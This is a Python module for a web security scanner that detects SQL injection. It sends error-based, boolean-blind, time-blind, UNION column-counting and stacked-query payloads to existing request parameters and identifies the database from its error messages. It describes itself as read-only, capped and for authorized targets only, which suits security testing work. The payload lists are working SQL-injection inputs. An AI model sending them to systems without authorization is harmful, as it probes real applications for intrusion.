"""Native SQL-injection detection engine (roadmap-2 §2, slice 1).

A careful, NON-destructive SQLi detector that tests parameters with evidence-based
techniques — error-based, boolean-based blind, time-based blind, UNION column
counting and (detection-only) stacked queries — and fingerprints the backend DBMS
from its error dialect (MySQL / PostgreSQL / MSSQL / Oracle / SQLite).

Design + safety:
  * Every signal is measured against a BASELINE (the original request) so a finding
    carries a concrete differentiator — a DB error that only appears with the
    payload, a boolean true/false response split, or a repeatable injected delay —
    never "the scanner said so". Confidence is earned: a lone signal is
    needs-validation; one strong clean differential is high; only two independent
    techniques agreeing on the same parameter reach "confirmed".
  * Read-only. It never extracts data, never reads table contents, never issues
    modifying/stacked write payloads, and never runs OS commands. UNION testing
    only counts columns; stacked testing only observes whether a benign
    ``; SELECT 1`` changes behaviour.
  * Bounded: time payloads are capped (``SAFE_MAX_SLEEP``), each parameter has a
    request budget, requests are rate-limited, and a cancel callback is honoured.
  * The HTTP transport is injectable (``send=``) so the detection logic is testable
    offline; the default transport reuses the project's ``requests`` + DEFAULT_UA
    convention.

Authorized targets only. This sends crafted input to the application under test.
"""

from __future__ import annotations

import re
import time
from dataclasses import dataclass, field
from urllib.parse import urlparse, urlencode, parse_qsl

from .utils import DEFAULT_UA

# --------------------------------------------------------------------------- #
# DBMS error signatures (public, well-known fingerprints)
# --------------------------------------------------------------------------- #
_DB_ERRORS: dict[str, list[str]] = {
    "MySQL": [
        r"SQL syntax.*MySQL", r"Warning.*\bmysqli?_", r"MySqlException",
        r"valid MySQL result", r"check the manual that corresponds to your (MySQL|MariaDB)",
        r"MySqlClient\.", r"com\.mysql\.jdbc", r"\bMariaDB\b.*error",
    ],
    "PostgreSQL": [
        r"PostgreSQL.*ERROR", r"\bpg_query\(\)", r"\bpg_exec\(\)", r"PSQLException",
        r"valid PostgreSQL result", r"Npgsql\.", r"org\.postgresql\.util\.PSQLException",
        r"unterminated quoted string at or near",
    ],
    "Microsoft SQL Server": [
        r"Microsoft SQL (Server|Native Client)", r"\bODBC SQL Server Driver\b",
        r"Unclosed quotation mark after the character string",
        r"SqlException", r"System\.Data\.SqlClient\.", r"\bSQLSTATE\b.*Microsoft",
        r"Incorrect syntax near",
    ],
    "Oracle": [
        r"\bORA-\d{5}\b", r"Oracle error", r"Oracle.*Driver", r"quoted string not properly terminated",
        r"oci_(parse|execute)", r"\bPLS-\d{5}\b",
    ],
    "SQLite": [
        r"SQLite/JDBCDriver", r"SQLite\.Exception", r"System\.Data\.SQLite\.SQLiteException",
        r"Warning.*sqlite_", r"\bsqlite3?\.OperationalError\b", r"\bSQLITE_ERROR\b",
        r"unrecognized token:", r"sqlite::memory:", r'near\s+"[^"]{0,40}":\s*syntax error',
        r"\bsqlite\b[^\n]{0,40}\berror\b",
    ],
}
_DB_ERRORS_COMPILED = {db: [re.compile(p, re.I) for p in pats] for db, pats in _DB_ERRORS.items()}

# --------------------------------------------------------------------------- #
# Payloads
# --------------------------------------------------------------------------- #
# Error probes: syntax-breakers that make a vulnerable backend emit a DB error.
ERROR_PROBES = ["'", '"', "')", "';", "'\"", "\\", "';--", "`"]

# Boolean-blind pairs: (TRUE-ish, FALSE-ish). The TRUE should behave like the
# baseline, the FALSE should differ. Both string- and numeric-context variants.
BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    ("' AND '1'='1'-- -", "' AND '1'='2'-- -"),
    (" AND 1=1", " AND 1=2"),
    (" AND 1=1-- -", " AND 1=2-- -"),
    ('" AND "1"="1', '" AND "1"="2'),
    ("' OR '1'='1' -- ", "' OR '1'='2' -- "),
    ("' OR 1=1 -- ", "' OR 1=2 -- "),
    ("' OR '1'='1' -- ", "' AND '1'='2' -- "),
]

SAFE_MAX_SLEEP = 5          # never ask the DB to sleep longer than this (seconds)

# Time-blind payloads per dialect. {t} is the sleep seconds (<= SAFE_MAX_SLEEP).
TIME_PAYLOADS: dict[str, list[str]] = {
    "MySQL": ["' AND SLEEP({t})-- -", "\" AND SLEEP({t})-- -", " AND SLEEP({t})-- -",
              "' AND (SELECT SLEEP({t}))-- -"],
    "PostgreSQL": ["' AND pg_sleep({t})-- -", "\"; SELECT pg_sleep({t})-- -",
                   " AND pg_sleep({t})-- -"],
    "Microsoft SQL Server": ["'; WAITFOR DELAY '0:0:{t}'-- -", "\"; WAITFOR DELAY '0:0:{t}'-- -",
                             " WAITFOR DELAY '0:0:{t}'-- -"],
    "Oracle": ["' AND DBMS_PIPE.RECEIVE_MESSAGE('a',{t})-- -",
               " AND DBMS_PIPE.RECEIVE_MESSAGE('a',{t})-- -"],
}

# Stacked-query probe (detection only; benign SELECT, never a write).
STACKED_PROBES = ["'; SELECT 1-- -", "; SELECT 1-- -"]

# UNION column counting (NULLs only — no data is read).
UNION_MAX_COLUMNS = 12


# --------------------------------------------------------------------------- #
# Response model + transport
# --------------------------------------------------------------------------- #
@dataclass
class Resp:
    status: int = 0
    text: str = ""
    elapsed: float = 0.0
    error: str = ""

    @property
    def length(self) -> int:
        return len(self.text or "")


@dataclass
class Target:
    """One injectable parameter to test."""
    url: str
    method: str = "GET"
    param: str = ""
    location: str = "query"      # query | body
    value: str = ""              # baseline value
    base_params: dict = field(default_factory=dict)   # the other params, kept constant
    headers: dict = field(default_factory=dict)
    cookies: dict = field(default_factory=dict)


def _default_send(method, url, *, params=None, data=None, headers=None,
                  cookies=None, timeout=15, verify=False) -> Resp:
    """Real transport: one request via ``requests``. Imported lazily so the module
    (and its tests) load without the dependency present."""
    try:
        import requests
        try:
            from urllib3.exceptions import InsecureRequestWarning
            requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
        except Exception:
            pass
    except Exception as e:  # pragma: no cover
        return Resp(error=f"requests unavailable: {e}")
    h = {"User-Agent": DEFAULT_UA, "Accept": "*/*"}
    h.update(headers or {})
    t0 = time.perf_counter()
    try:
        r = requests.request(method.upper(), url, params=params, data=data, headers=h,
                             cookies=cookies, timeout=timeout, verify=verify,
                             allow_redirects=False)
        return Resp(status=r.status_code, text=r.text or "", elapsed=time.perf_counter() - t0)
    except Exception as e:
        return Resp(error=str(e)[:200], elapsed=time.perf_counter() - t0)


# --------------------------------------------------------------------------- #
# Candidate discovery
# --------------------------------------------------------------------------- #
def candidates(endpoints: list[dict], *, max_params: int = 50) -> list[Target]:
    """Turn params.inventory() endpoints into per-parameter test targets.

    GET params are tested in the query string; POST params in the body. Only
    parameters that already exist on the endpoint are tested — nothing is invented.
    """
    out: list[Target] = []
    seen: set[tuple] = set()
    for ep in endpoints or []:
        url = ep.get("url", "")
        method = (ep.get("method") or "GET").upper()
        if not url:
            continue
        parsed = urlparse(url)
        qs = dict(parse_qsl(parsed.query, keep_blank_values=True))
        location = "body" if method in ("POST", "PUT", "PATCH") else "query"
        base_url = url.split("?", 1)[0] if location == "query" else url
        for name in ep.get("params", []) or []:
            if not name:
                continue
            key = (base_url, method, location, name)
            if key in seen:
                continue
            seen.add(key)
            base = {k: v for k, v in qs.items() if k != name} if location == "query" else {}
            out.append(Target(url=base_url, method=method, param=name, location=location,
                              value=qs.get(name, "1"), base_params=base))
            if len(out) >= max_params:
                return out
    return out


# --------------------------------------------------------------------------- #
# Response comparison helpers
# --------------------------------------------------------------------------- #
def _len_close(a: int, b: int, tol: float = 0.03) -> bool:
    return abs(a - b) <= tol * max(a, b, 1)


def _differs(a: Resp, b: Resp) -> bool:
    """True when two responses are meaningfully different (status or body size)."""
    if a.status != b.status:
        return True
    return not _len_close(a.length, b.length)


def fingerprint_db(text: str) -> str:
    """Return the DBMS whose error dialect appears in ``text`` (or "")."""
    for db, pats in _DB_ERRORS_COMPILED.items():
        if any(p.search(text or "") for p in pats):
            return db
    return ""


# --------------------------------------------------------------------------- #
# Request building
# --------------------------------------------------------------------------- #
def _mutate(t: Target, injected: str):
    """Build (params, data) dicts for a request with the target param set to
    ``injected`` and the other parameters kept at their baseline values."""
    val = f"{t.value}{injected}"
    if t.location == "body":
        data = dict(t.base_params); data[t.param] = val
        return None, data
    params = dict(t.base_params); params[t.param] = val
    return params, None


# --------------------------------------------------------------------------- #
# Evidence / finding assembly
# --------------------------------------------------------------------------- #
_REMEDIATION = ("Use parameterised queries / prepared statements and an allow-list "
                "for the affected input; never build SQL by string concatenation.")


def _finding(t: Target, technique: str, payload: str, evidence: str, *,
             confidence: str, db: str = "", severity: str = "high") -> dict:
    return {
        "category": "SQL injection", "technique": technique,
        "title": f"{technique} SQL injection in '{t.param}' ({t.location})",
        "severity": severity, "confidence": confidence,
        "url": t.url, "method": t.method, "parameter": t.param, "location": t.location,
        "payload": payload, "evidence": evidence[:600], "db": db,
        "description": (f"The '{t.param}' {t.location} parameter appears injectable via "
                        f"{technique.lower()}."),
        "remediation": _REMEDIATION, "source": "native-sqli", "references": [],
    }


# --------------------------------------------------------------------------- #
# Detection techniques (each takes an injected transport)
# --------------------------------------------------------------------------- #
def detect_error(send, t: Target, baseline: Resp, *, verify=False, timeout=15) -> list[dict]:
    """Error-based: a DB error dialect that appears with a probe but not at baseline."""
    base_db = fingerprint_db(baseline.text)
    out = []
    for probe in ERROR_PROBES:
        params, data = _mutate(t, probe)
        r = send(t.method, t.url, params=params, data=data, headers=t.headers,
                 cookies=t.cookies, timeout=timeout, verify=verify)
        if r.error:
            continue
        db = fingerprint_db(r.text)
        if db and not base_db:
            m = _first_error_snippet(r.text, db)
            out.append(_finding(t, "Error-based", probe, f"{db} error triggered: {m}",
                                confidence="high", db=db))
            break   # one error signature is enough to establish the technique
    return out


def _first_error_snippet(text: str, db: str) -> str:
    for p in _DB_ERRORS_COMPILED.get(db, []):
        m = p.search(text or "")
        if m:
            s = max(0, m.start() - 20)
            return (text[s:m.end() + 40]).strip()
    return "(matched error signature)"


def detect_boolean(send, t: Target, baseline: Resp, *, verify=False, timeout=15) -> list[dict]:
    """Boolean-blind: TRUE payload tracks the baseline, FALSE payload diverges."""
    hits = 0
    first_evidence = ""
    first_payload = ""
    # Secondary pattern: the application may expand the result set for TRUE
    # (e.g. `' OR '1'='1' -- `) instead of matching the benign baseline. Accept
    # that only when two independent TRUE/FALSE pairs agree on both responses.
    alt_hits = 0
    alt_true: Resp | None = None
    alt_false: Resp | None = None
    alt_evidence = ""
    alt_payload = ""
    for true_p, false_p in BOOLEAN_PAIRS:
        pt, dt = _mutate(t, true_p)
        rt = send(t.method, t.url, params=pt, data=dt, headers=t.headers,
                  cookies=t.cookies, timeout=timeout, verify=verify)
        pf, df = _mutate(t, false_p)
        rf = send(t.method, t.url, params=pf, data=df, headers=t.headers,
                  cookies=t.cookies, timeout=timeout, verify=verify)
        if rt.error or rf.error:
            continue
        # TRUE ~ baseline, FALSE != baseline, and TRUE != FALSE
        if (not _differs(baseline, rt)) and _differs(baseline, rf) and _differs(rt, rf):
            hits += 1
            if not first_evidence:
                first_payload = f"{true_p}  /  {false_p}"
                first_evidence = (f"TRUE (len {rt.length}, {rt.status}) matched baseline "
                                  f"(len {baseline.length}); FALSE (len {rf.length}, {rf.status}) diverged.")
        elif (rt.status < 500 and rf.status < 500 and _differs(rt, rf)):
            if alt_true is None:
                alt_true, alt_false = rt, rf
                alt_hits = 1
                alt_payload = f"{true_p}  /  {false_p}"
                alt_evidence = (f"TRUE payload (len {rt.length}, {rt.status}) and FALSE payload "
                                f"(len {rf.length}, {rf.status}) diverged consistently.")
            elif (not _differs(rt, alt_true)) and (not _differs(rf, alt_false)):
                alt_hits += 1
    if hits == 0 and alt_hits >= 2:
        hits = alt_hits
        first_payload = alt_payload
        first_evidence = (f"{alt_evidence} Replicated across {alt_hits} independent TRUE/FALSE "
                          "payload pairs.")
    if hits:
        conf = "high" if hits >= 2 else "needs-validation"
        return [_finding(t, "Boolean-based blind", first_payload, first_evidence, confidence=conf)]
    return []


def detect_time(send, t: Target, baseline: Resp, *, sleep=SAFE_MAX_SLEEP,
                verify=False, timeout=None) -> list[dict]:
    """Time-blind: an injected sleep delays the response repeatably; a 0s control does not."""
    sleep = max(1, min(int(sleep), SAFE_MAX_SLEEP))
    timeout = timeout or (sleep + 12)
    for db, templates in TIME_PAYLOADS.items():
        for tmpl in templates:
            payload = tmpl.format(t=sleep)
            params, data = _mutate(t, payload)
            r1 = send(t.method, t.url, params=params, data=data, headers=t.headers,
                      cookies=t.cookies, timeout=timeout, verify=verify)
            if r1.error or r1.elapsed < sleep * 0.8:
                continue
            # control: same payload shape with 0s must NOT delay
            cparams, cdata = _mutate(t, tmpl.format(t=0))
            rc = send(t.method, t.url, params=cparams, data=cdata, headers=t.headers,
                      cookies=t.cookies, timeout=timeout, verify=verify)
            if rc.error or rc.elapsed >= sleep * 0.8:
                continue   # control also slow -> not reliable timing, skip
            # confirm with a second timed request to cut false positives
            r2 = send(t.method, t.url, params=params, data=data, headers=t.headers,
                      cookies=t.cookies, timeout=timeout, verify=verify)
            if r2.error or r2.elapsed < sleep * 0.8:
                continue
            ev = (f"Injected SLEEP({sleep}) delayed the response to "
                  f"{r1.elapsed:.1f}s and {r2.elapsed:.1f}s; 0s control returned in {rc.elapsed:.1f}s.")
            return [_finding(t, "Time-based blind", payload, ev, confidence="high", db=db)]
    return []


def detect_union(send, t: Target, baseline: Resp, *, verify=False, timeout=15) -> list[dict]:
    """UNION: find the column count at which the UNION stops erroring (NULLs only)."""
    base_db = fingerprint_db(baseline.text)
    for cols in range(1, UNION_MAX_COLUMNS + 1):
        payload = "' UNION SELECT " + ",".join(["NULL"] * cols) + "-- -"
        params, data = _mutate(t, payload)
        r = send(t.method, t.url, params=params, data=data, headers=t.headers,
                 cookies=t.cookies, timeout=timeout, verify=verify)
        if r.error:
            continue
        db = fingerprint_db(r.text)
        if db and not base_db:
            continue   # still erroring at this column count — try more columns
        # no DB error at this width AND the response changed from baseline => likely the match
        if _differs(baseline, r) and not db:
            ev = f"UNION SELECT with {cols} column(s) returned without a DB error (baseline differed)."
            return [_finding(t, "UNION-based", payload, ev, confidence="needs-validation")]
    return []


def detect_stacked(send, t: Target, baseline: Resp, *, verify=False, timeout=15) -> list[dict]:
    """Stacked-query (DETECTION ONLY): does a benign ';SELECT 1' change behaviour?"""
    for probe in STACKED_PROBES:
        params, data = _mutate(t, probe)
        r = send(t.method, t.url, params=params, data=data, headers=t.headers,
                 cookies=t.cookies, timeout=timeout, verify=verify)
        if r.error:
            continue
        db = fingerprint_db(r.text)
        if db and not fingerprint_db(baseline.text):
            # the stacked statement produced a DB error -> stacking may be possible
            return [_finding(t, "Stacked queries", probe,
                             f"Stacked statement produced a {db} error (detection only; "
                             "no write/OS payloads were sent).",
                             confidence="needs-validation", db=db, severity="high")]
    return []


# --------------------------------------------------------------------------- #
# Per-parameter + batch orchestration
# --------------------------------------------------------------------------- #
_TECHNIQUES = {"error": detect_error, "boolean": detect_boolean, "time": detect_time,
               "union": detect_union, "stacked": detect_stacked}


def _rank_confidence(findings: list[dict]) -> None:
    """Promote to 'confirmed' only when >=2 independent techniques agree on the param."""
    techs = {f["technique"] for f in findings}
    if len(techs) >= 2:
        for f in findings:
            f["confidence"] = "confirmed"


def scan_parameter(t: Target, *, send=None, techniques=None, sleep=SAFE_MAX_SLEEP,
                   delay=0.0, verify=False, timeout=15, cancel=None) -> list[dict]:
    """Test one parameter with the chosen techniques. Returns 0+ findings."""
    send = send or _default_send
    techniques = techniques or ["error", "boolean", "time"]
    baseline = send(t.method, t.url, params=(t.base_params | {t.param: t.value}) if t.location == "query" else None,
                    data=(t.base_params | {t.param: t.value}) if t.location == "body" else None,
                    headers=t.headers, cookies=t.cookies, timeout=timeout, verify=verify)
    if baseline.error:
        return []
    findings: list[dict] = []
    for name in techniques:
        if cancel and cancel():
            break
        fn = _TECHNIQUES.get(name)
        if not fn:
            continue
        kwargs = {"verify": verify, "timeout": timeout}
        if name == "time":
            kwargs = {"verify": verify, "sleep": sleep}
        findings += fn(send, t, baseline, **kwargs)
        if delay:
            time.sleep(delay)
    _rank_confidence(findings)
    return findings


def scan(targets: list[Target], *, send=None, techniques=None, sleep=SAFE_MAX_SLEEP,
         delay=0.0, verify=False, timeout=15, max_targets=40, cancel=None) -> dict:
    """Test many parameters. Returns {findings, tested, candidates, warnings, error}."""
    result = {"findings": [], "tested": 0, "candidates": len(targets or []),
              "warnings": [], "error": ""}
    for t in (targets or [])[:max_targets]:
        if cancel and cancel():
            result["warnings"].append("cancelled")
            break
        result["findings"] += scan_parameter(t, send=send, techniques=techniques, sleep=sleep,
                                              delay=delay, verify=verify, timeout=timeout,
                                              cancel=cancel)
        result["tested"] += 1
    return result
